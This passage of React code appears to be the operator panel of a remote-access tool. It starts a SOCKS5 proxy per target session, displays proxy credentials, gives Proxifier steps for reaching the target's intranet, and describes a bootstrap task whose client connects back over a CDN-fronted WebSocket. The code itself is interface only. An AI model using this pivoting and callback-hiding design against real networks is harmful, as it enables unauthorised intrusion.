                  className="border-input bg-background h-8 w-full rounded-md border px-2 font-mono text-xs disabled:opacity-50"
                >
                  <option value="0">{t("Auto (first free port)")}</option>
                  {Array.from({ length: 10 }, (_, i) => 1080 + i).map((p) => (
                    <option key={p} value={String(p)}>
                      {p}
                      {tunnel && tunnel.port === p ? ` (${t("current")})` : ""}
                    </option>
                  ))}
                </select>
              </div>
              {!tunnel ? (
                <Button size="sm" className="h-8" onClick={startTunnel} disabled={tunnelBusy || session.status !== "active"}>
                  {tunnelBusy ? t("Starting…") : t("Start proxy")}
                </Button>
              ) : (
                <div className="flex gap-2">
                  {portChange && (
                    <Button size="sm" className="h-8" onClick={startTunnel} disabled={tunnelBusy}>
                      {tunnelBusy ? t("Starting…") : t("Switch to {port}", { port: portSel })}
                    </Button>
                  )}
                  <Button size="sm" variant="destructive" className="h-8" onClick={stopTunnel} disabled={tunnelBusy}>
                    {t("Stop proxy")}
                  </Button>
                </div>
              )}
              {tunnel && (
                <span
                  className={cn(
                    "flex items-center gap-1.5 pb-1.5 text-xs",
                    tunnel.attached ? "text-emerald-600 dark:text-emerald-400" : "text-amber-600 dark:text-amber-400",
                  )}
                >
                  <span
                    className={cn(
                      "size-1.5 rounded-full",
                      tunnel.attached ? "bg-emerald-500" : "animate-pulse bg-amber-500",
                    )}
                  />
                  {tunnel.attached ? t("Target client connected") : t("Waiting for target client…")}
                </span>
              )}
            </div>

            {tunnel ? (
              <>
                <div className="divide-y rounded-md border">
                  {[
                    { label: t("SOCKS5 address"), value: tunnel.socks_addr, copy: true },
                    { label: t("Username"), value: tunnel.username, copy: true },
                    { label: t("Password"), value: tunnel.password, copy: true },
                    { label: t("Status"), value: tunnel.attached ? t("Target client connected") : t("Waiting for target client…"), copy: false },
                  ].map((row) => (
                    <div key={row.label} className="flex items-center gap-3 px-3 py-2">
                      <span className="text-muted-foreground w-36 shrink-0 text-xs">{row.label}</span>
                      <span className="min-w-0 flex-1 truncate font-mono text-xs" title={row.value}>
                        {row.value}
                      </span>
                      {row.copy && (
                        <Button
                          variant="ghost"
                          size="icon"
                          className="size-7 shrink-0"
                          title={t("Copy")}
                          onClick={() => copyText(row.value, row.value)}
                        >
                          <CopyIcon className="size-3.5" />
                        </Button>
                      )}
                    </div>
                  ))}
                </div>
                <div className="bg-muted/40 rounded-md border p-3 text-xs leading-relaxed">
                  <p className="mb-1.5 font-medium">{t("Proxifier setup")}</p>
                  <ol className="text-muted-foreground list-decimal space-y-1 pl-4">
                    <li>{t("Proxifier → Profile → Proxy Servers → Add")}</li>
                    <li>
                      {t("Address {addr}, protocol SOCKS5, enable Authentication and paste the username/password above", {
                        addr: tunnel.socks_addr,
                      })}
                    </li>
                    <li>{t("Add a Proxification Rule pointing the programs that need intranet access at this proxy")}</li>
                    <li>{t("Proxy several targets at once: one session per port (1080-1089), one Proxy Server entry each")}</li>
                  </ol>
                </div>
              </>
            ) : (
              <p className="text-muted-foreground text-xs leading-relaxed">
                {t(
                  "Start the proxy to expose this target's intranet through a public SOCKS5 port. The bootstrap is sent as a task — the client connects back over WebSocket (CDN-fronted) and the port becomes usable ~10s later.",
                )}
              </p>
            )}
          </div>
        </TabsContent>
      </Tabs>

      {/* file preview */}
      <Dialog open={preview !== null} onOpenChange={(o) => !o && setPreview(null)}>
        <DialogContent className="sm:max-w-3xl">
          <DialogHeader>
            <DialogTitle className="font-mono text-sm">{preview?.name}</DialogTitle>
          </DialogHeader>
          <pre className="bg-muted max-h-[60vh] overflow-auto rounded p-3 font-mono text-[11px] whitespace-pre-wrap">
            {preview?.text}
          </pre>
        </DialogContent>
      </Dialog>
    </div>
  );
}
